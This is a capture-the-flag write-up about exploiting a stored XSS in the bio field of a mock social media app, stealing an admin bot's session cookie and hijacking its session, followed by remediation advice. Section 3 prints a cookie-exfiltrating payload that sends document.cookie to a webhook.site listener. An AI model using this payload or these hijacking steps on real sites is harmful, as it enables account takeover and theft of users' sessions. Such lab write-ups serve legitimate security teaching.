# Web Application Security Analysis: Stored XSS & Session Hijacking

## Objective
To identify and exploit input validation vulnerabilities within a custom web application (`tweeter.umdctf.io`), exfiltrate administrative session tokens, and perform session hijacking to gain unauthorized access to restricted administrative dashboards.

## Tech Stack & Tools
*   **Target Environment:** Custom Web Application (Mock Social Media Platform)
*   **Vulnerability Class:** Stored Cross-Site Scripting (XSS), Broken Access Control, Plaintext Credential Storage
*   **Tools:** Safari Web Inspector (Developer Tools), Webhook.site (OOB Listener), JavaScript

---

## Exploitation & Attack Narrative

### 1. Reconnaissance & Trial-and-Error
I began by analyzing the main feed of the application. I observed that other users were attempting to inject `<script>` tags into their posts, but the application safely rendered them as plaintext. 

Hypothesizing that the developers might have sanitized the main post bodies but forgotten to sanitize user metadata, I began testing other input fields. I injected a standard XSS test payload (`<img src=1 onerror="alert('alert!')">`) into my username and made a test post, but it failed to execute. 

I then pivoted to the **Bio** field in the Settings page. Upon navigating to my Profile, the payload executed and the alert popped up, confirming a **Stored XSS** vulnerability.


<img width="1912" height="966" alt="7" src="https://github.com/user-attachments/assets/99275461-6322-4139-b00b-bcaeb8dd1ed5" />


### 2. UI Enumeration & Identifying the Target
While analyzing the main feed, I noticed a distinct UI difference: certain users had a "Blue" status (blue usernames and checkmarks), while my account was standard gray. Additionally, a panel on the side advertised a "Blue" tier with "TBD" benefits. 

I deduced that the automated "Admin Bot" (which simulates an administrator reviewing reported links) likely held this "Blue" VIP status. The goal became clear: steal the Admin Bot's session cookie to inherit its privileges and discover the hidden benefits.

<img width="2526" height="1371" alt="8 blue why? " src="https://github.com/user-attachments/assets/584d407f-c25d-4d01-a8c3-59ad3d65a9c5" />

### 3. Payload Weaponization & Data Exfiltration
I altered my Bio payload to silently steal document cookies using the Fetch API, encoding the cookie to prevent special characters from breaking the HTTP request:
`<img src=x onerror="fetch('https://webhook.site/[ID]?cookie=' + encodeURIComponent(document.cookie))">`

After saving the payload, I navigated to the Admin Bot portal and submitted the URL to my compromised profile. 


<img width="1920" height="973" alt="10" src="https://github.com/user-attachments/assets/d48a8801-e243-4605-8dcf-c1c3909ecce9" />

Monitoring my out-of-band listener (Webhook.site), I successfully captured the automated headless browser's HTTP GET request. The query string contained the Admin Bot's Base64-encoded session cookie: `user=f8xEiBYXNPEjKnoB4lu+uiO4NoWPdhjDtvKoOWcSdzg%3Dadmin`.

<img width="1918" height="969" alt="11" src="https://github.com/user-attachments/assets/f3fbaaa3-3fdd-461a-ba42-028446fe258c" />


### 4. Session Hijacking & The "Fresh Account" Pivot
Using Safari's Web Inspector, I attempted to perform a session hijack by deleting my standard user cookie and replacing it with the stolen Admin cookie. However, refreshing the page resulted in a failed authentication state. 

Instead of pivoting to a complex DOM-scraping attack, I hypothesized that the active session state was conflicting with the injected cookie. **The Pivot:** I created a brand new, clean account. Before navigating through the application, I immediately went into the Web Inspector, injected the Admin cookie, and refreshed the page. The session hijack was successful.


<img width="1920" height="1080" alt="image (2)" src="https://github.com/user-attachments/assets/10d8ec67-3bc5-4d48-83d3-b16fda0451ce" />

### 5. Privilege Escalation & Impact Analysis
Upon refreshing the page with the Admin cookie, the application's top navigation bar updated to reveal two restricted directories: **Admin Panel** and **Manage Users**.


<img width="1920" height="1080" alt="image (4)" src="https://github.com/user-attachments/assets/f576a6e3-374e-441b-ad82-74fb1dee9887" />


Navigating to the "Manage Users" dashboard revealed the severe business impact of this vulnerability chain. Not only was the Capture The Flag (CTF) target found (`flag{now_pay_44_billion_dollars_to_become_ceo}`), but the dashboard exposed the plaintext passwords of every user registered in the database, highlighting a critical failure in credential storage practices.

<img width="1920" height="1080" alt="Image February 21, 2026 - 6_24PM (1)" src="https://github.com/user-attachments/assets/a40cfd43-1c82-42ef-948f-761902d5623c" />

---

## Remediation Recommendations
1. **Strict Input Sanitization:** Implement robust HTML entity encoding on all user-controlled metadata fields (e.g., Bios, Usernames) prior to rendering them in the DOM to neutralize malicious tags.
2. **HttpOnly Cookies:** Append the `HttpOnly` flag to session cookies to prevent client-side JavaScript (`document.cookie`) from accessing sensitive session tokens.
3. **Cryptographic Hashing:** Immediately deprecate plaintext credential storage. Implement strong, salted cryptographic hashes (e.g., bcrypt, Argon2) for all user passwords.
